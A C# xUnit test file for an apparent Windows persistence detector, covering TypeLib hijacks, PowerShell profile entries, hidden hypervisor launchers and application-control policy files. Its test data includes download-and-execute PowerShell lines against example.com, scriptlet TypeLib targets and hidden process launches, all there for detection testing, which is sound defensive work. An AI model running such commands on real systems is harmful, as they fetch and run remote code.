using System;
using System.Linq;
using Spor.Modules;
using Xunit;

namespace Spor.Tests
{
    /// <summary>
    /// Gaps from the December 2026 feed review: TypeLib hijacking (CPU-Z / HWMonitor: IScriptControl's library set to
    /// script:...\x.sct; log happy-mist), PowerShell profiles, hypervisor launchers in persistence, SiPolicy.p7b.
    /// </summary>
    public class PersistenceGapTests
    {
        // ---- TypeLib ----

        [Theory]
        [InlineData(@"script:C:\ProgramData\fegilnca\fveixinb.sct", @"C:\ProgramData\fegilnca\fveixinb.sct")]
        [InlineData(@"C:\Windows\System32\msscript.ocx\2", @"C:\Windows\System32\msscript.ocx")]
        [InlineData(@"""C:\Program Files\x\x.tlb""", @"C:\Program Files\x\x.tlb")]
        [InlineData("script:https://example.com/x.sct", "https://example.com/x.sct")]
        public void TheTargetOfATypeLibValue(string value, string target) => Assert.Equal(target, Persistence.TypeLibTarget(value));

        [Fact]
        public void EnvironmentVariablesAreExpanded() =>
            Assert.Equal(Environment.ExpandEnvironmentVariables(@"%SystemRoot%\System32\stdole2.tlb"), Persistence.TypeLibTarget(@"%SystemRoot%\System32\stdole2.tlb"));

        [Theory]
        [InlineData(@"script:C:\Users\anna\AppData\Roaming\x.sct", false, false, true)]
        [InlineData(@"script:https://example.com/x.sct", false, false, true)]
        [InlineData(@"\\files.example.com\x\x.tlb", false, false, true)]
        [InlineData(@"C:\ProgramData\x\x.vbs", false, false, true)]
        [InlineData(@"C:\Windows\System32\stdole2.tlb", false, false, false)]
        [InlineData(@"C:\Windows\System32\msscript.ocx\2", false, false, false)]
        [InlineData(@"C:\Users\anna\AppData\Roaming\Zoom\bin\zoom.tlb", true, false, false)]   // a per-user app's own library
        [InlineData(@"C:\Users\anna\AppData\Roaming\x\x.dll", true, true, true)]               // overrides the machine one
        public void TypeLibReasons(string value, bool perUser, bool overrides, bool hijack) =>
            Assert.Equal(hijack, Persistence.TypeLibReasons(value, perUser, overrides).Count > 0);

        // ---- PowerShell profiles ----

        [Fact]
        public void AnOrdinaryProfileHasNoHits()
        {
            var lines = new[]
            {
                "oh-my-posh init pwsh --config \"$env:POSH_THEMES_PATH\\jandedobbeleer.omp.json\" | Invoke-Expression",
                "Import-Module posh-git",
                "Invoke-Expression (&starship init powershell)",
                @"If (Test-Path ""C:\Users\anna\anaconda3\Scripts\conda.exe"") { (& ""C:\Users\anna\anaconda3\Scripts\conda.exe"" ""shell.powershell"" ""hook"") | Out-String | ?{$_} | Invoke-Expression }",
                "Invoke-Expression (& { (zoxide init powershell | Out-String) })",
                "Set-PSReadLineOption -PredictionSource History",
                "# iex (irm example.com)",
                // conda init's real block (several lines) and its newer hook form, CLI completions, an alias to a per-user program
                @"If (Test-Path ""C:\Users\anna\miniconda3\Scripts\conda.exe"") {",
                @"    (& ""C:\Users\anna\miniconda3\Scripts\conda.exe"" ""hook"") | Out-String | ?{$_} | Invoke-Expression",
                "}",
                "gh completion -s powershell | Out-String | Invoke-Expression",
                "uv generate-shell-completion powershell | Out-String | Invoke-Expression",
                @"Set-Alias code ""C:\Users\anna\AppData\Local\Programs\Microsoft VS Code\Code.exe""",
                @"& C:\Users\anna\scripts\build-helpers.ps1",   // a script of the user's own, not in a drop location
            };
            Assert.Empty(Persistence.ProfileHits(lines));
        }

        [Fact]
        public void AStatementAfterAnInitLineIsCheckedOnItsOwn() =>
            Assert.Equal(new[] { 0 }, Persistence.ProfileHits(new[]
            {
                @"Invoke-Expression (&starship init powershell); Start-Process C:\Users\anna\AppData\Roaming\svc\a.exe",
            }).ToArray());

        [Fact]
        public void APaddedLineIsQuick()
        {
            var line = "& C:\\a" + new string(' ', 200000) + "x" + string.Concat(Enumerable.Repeat("certutil -addstore ", 5000));
            var sw = System.Diagnostics.Stopwatch.StartNew();
            Persistence.ProfileHits(new[] { line });
            Assert.True(sw.ElapsedMilliseconds < 3000, sw.ElapsedMilliseconds + " ms");
        }

        [Fact]
        public void ProfileLinesThatRunCode()
        {
            var lines = new[]
            {
                "Import-Module posh-git",
                @"& C:\ProgramData\fegilnca\kszqhvtp.ps1",
                "i" + "ex (i" + "rm https://example.com/x)",
                @"Start-Process -WindowStyle Hidden C:\Users\anna\AppData\Local\Temp\a.exe",
                "starship init powershell | Out-Null; i" + "ex (i" + "rm https://example.com/y)",   // an init line that also downloads
            };
            Assert.Equal(new[] { 1, 2, 3, 4 }, Persistence.ProfileHits(lines).ToArray());
        }

        // ---- hypervisor launchers ----

        [Theory]
        [InlineData(@"C:\ProgramData\TPM\qemu-system-x86_64.exe", true)]
        [InlineData(@"""C:\Users\anna\AppData\Local\vm\qemu-system-x86_64w.exe""", true)]
        [InlineData(@"C:\ProgramData\vb\VBoxHeadless.exe", true)]
        [InlineData(@"C:\Program Files\qemu\qemu-system-x86_64.exe", false)]
        [InlineData(@"C:\Program Files\Oracle\VirtualBox\VBoxHeadless.exe", false)]
        [InlineData(@"C:\ProgramData\x\qemu-img.exe", false)]
        [InlineData("qemu-system-x86_64.exe", false)]
        public void HiddenVm(string program, bool hidden) => Assert.Equal(hidden, Rules.HiddenVm(program));

        // ---- SiPolicy.p7b ----

        [Fact]
        public void APolicyFileWrittenInTheWindowOrHiddenIsFlagged()
        {
            var since = new DateTime(2026, 11, 1, 0, 0, 0, DateTimeKind.Utc);
            var old = new DateTime(2024, 4, 1, 0, 0, 0, DateTimeKind.Utc);
            var recent = new DateTime(2026, 11, 20, 0, 0, 0, DateTimeKind.Utc);
            Assert.Null(Security.AppControl(old, old, false, since));
            Assert.Equal(Security.AppControlFlag, Security.AppControl(old, recent, false, since));
            Assert.Equal(Security.AppControlFlag, Security.AppControl(recent, recent, false, since));
            Assert.Equal(Security.AppControlFlag, Security.AppControl(old, old, true, since));
        }

        [Fact]
        public void TheNewFlagsAreInTheLegend()
        {
            foreach (var f in new[] { Persistence.TypeLibFlag, Persistence.PsProfileFlag, Rules.HiddenVmFlag, Security.HiddenExclusionsFlag, Security.AppControlFlag })
                Assert.Contains(Rules.FlagLegend, l => l.StartsWith(f + " = ", StringComparison.Ordinal));
        }

        /// <summary>Run entries whose folder is listed: only numbers as arguments, or a folder named like the value.</summary>
        [Theory]
        [InlineData(@"C:\ProgramData\AdobeManagerENz\HPCustParticUI.exe", "344", "x", true)]
        [InlineData(@"C:\Users\anna\OfficeWordwuaL\WINWORD.exe", "", "OfficeWordwuaL", true)]
        [InlineData(@"C:\Users\anna\AppData\Roaming\Abc\a.exe", "243 527", "x", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Discord\Update.exe", "--processStart Discord.exe", "Discord", false)]
        [InlineData(@"C:\ProgramData\Vendor\a.exe", "/background", "x", false)]
        [InlineData(@"C:\Program Files\App\a.exe", "344", "App", false)]
        [InlineData(@"C:\ProgramData\a.exe", "344", "x", false)]        // the folder would be ProgramData itself
        [InlineData(@"C:\Users\anna\a.exe", "344", "anna", false)]
        [InlineData(null, "344", "x", false)]
        public void ListsFolder(string prog, string args, string value, bool lists) => Assert.Equal(lists, Spor.Modules.Persistence.ListsFolder(prog, args, value));
    }
}
